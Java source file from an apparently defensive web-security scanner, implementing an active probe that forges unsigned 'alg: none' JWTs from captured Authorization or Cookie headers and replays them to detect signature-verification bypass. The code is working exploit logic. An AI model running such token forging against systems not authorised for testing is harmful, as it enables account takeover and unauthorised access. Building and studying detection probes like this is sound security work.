package com.roletrace.prober;

import com.roletrace.core.model.AuthEvent;
import com.roletrace.core.model.HttpExchange;
import com.roletrace.core.model.TokenArtifact;
import com.roletrace.core.model.TokenType;
import com.roletrace.util.JwtInspector;

import java.util.Locale;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;

/**
 * Autonomous active probe for JWT Signature Verification Bypass (CVE-2015-9235 / CWE-347).
 *
 * <p>When a server issues or verifies a signed JSON Web Token (RS256, ES256, HS256), this probe
 * tests whether the server's backend JWT library is vulnerable to the classic {@code alg: none}
 * signature exclusion flaw. It crafts an unsigned {@code {"alg":"none"}} token retaining the
 * original payload claims and replays it against the authenticated endpoint. If the server
 * accepts the unsigned token with HTTP 2xx, it proves a 100% confirmed critical signature bypass.</p>
 */
public final class ActiveJwtNoneProbe implements ActiveProbe {

    private final Set<String> probedEndpoints = ConcurrentHashMap.newKeySet();

    @Override
    public String probeType() {
        return "JWT_ALG_NONE_BYPASS";
    }

    @Override
    public boolean shouldProbe(AuthEvent event, HttpExchange exchange) {
        if (exchange == null) return false;
        if (exchange.statusCode() < 200 || exchange.statusCode() >= 300) return false;

        String rawJwt = extractRawJwt(exchange);
        if (rawJwt == null) return false;

        JwtInspector.JwtInfo info = JwtInspector.inspect(rawJwt);
        if (!info.isJwt || info.algIsNone) return false; // Already unsigned or not a JWT

        String endpointKey = exchange.host() + ":" + exchange.path();
        return probedEndpoints.add(endpointKey);
    }

    @Override
    public HttpExchange buildProbeRequest(AuthEvent event, HttpExchange exchange) {
        String authHeader = exchange.requestHeader("Authorization");
        if (authHeader != null && authHeader.regionMatches(true, 0, "Bearer ", 0, 7)) {
            String rawJwt = authHeader.substring(7).trim();
            String craftedNoneJwt = JwtInspector.craftAlgNoneToken(rawJwt);
            if (craftedNoneJwt == null) return null;

            return exchange.toBuilder()
                    .exchangeId(java.util.UUID.randomUUID().toString())
                    .timestampMillis(System.currentTimeMillis())
                    .toolSource("RoleTrace_ACTIVE_PROBE")
                    .requestHeader("X-RoleTrace-Probe", "JWT-ALG-NONE-BYPASS")
                    .replaceRequestHeader("Authorization", "Bearer " + craftedNoneJwt)
                    .build();
        }

        String cookieHeader = exchange.requestHeader("Cookie");
        if (cookieHeader != null) {
            for (String pair : cookieHeader.split(";")) {
                String[] kv = pair.trim().split("=", 2);
                if (kv.length == 2 && JwtInspector.inspect(kv[1].trim()).isJwt) {
                    String craftedNoneJwt = JwtInspector.craftAlgNoneToken(kv[1].trim());
                    if (craftedNoneJwt != null) {
                        String newCookie = cookieHeader.replace(kv[1].trim(), craftedNoneJwt);
                        return exchange.toBuilder()
                                .exchangeId(java.util.UUID.randomUUID().toString())
                                .timestampMillis(System.currentTimeMillis())
                                .toolSource("RoleTrace_ACTIVE_PROBE")
                                .requestHeader("X-RoleTrace-Probe", "JWT-ALG-NONE-BYPASS")
                                .replaceRequestHeader("Cookie", newCookie)
                                .build();
                    }
                }
            }
        }

        return null;
    }

    private String extractRawJwt(HttpExchange exchange) {
        String authHeader = exchange.requestHeader("Authorization");
        if (authHeader != null && authHeader.regionMatches(true, 0, "Bearer ", 0, 7)) {
            return authHeader.substring(7).trim();
        }

        String cookieHeader = exchange.requestHeader("Cookie");
        if (cookieHeader != null) {
            for (String pair : cookieHeader.split(";")) {
                String[] kv = pair.trim().split("=", 2);
                if (kv.length == 2 && JwtInspector.inspect(kv[1].trim()).isJwt) {
                    return kv[1].trim();
                }
            }
        }
        return null;
    }

    @Override
    public boolean verifyExploit(HttpExchange originalExchange, HttpExchange probeResponse) {
        if (probeResponse == null) return false;
        int status = probeResponse.statusCode();

        // Standard rejection codes indicate the verifier properly enforces signature
        if (status == 401 || status == 403 || status == 400) return false;

        if (status >= 200 && status < 300) {
            if (com.roletrace.interpreter.TrafficInterpreter.isApplicationError(probeResponse)) {
                return false;
            }
            String body = probeResponse.responseBody();
            if (body != null && !body.isBlank()) {
                String lower = body.toLowerCase(Locale.ROOT);
                if (lower.contains("invalid token") || lower.contains("unauthorized")
                        || lower.contains("signature verification failed") || lower.contains("token expired")) {
                    return false;
                }
            }
            return true;
        }
        return false;
    }
}
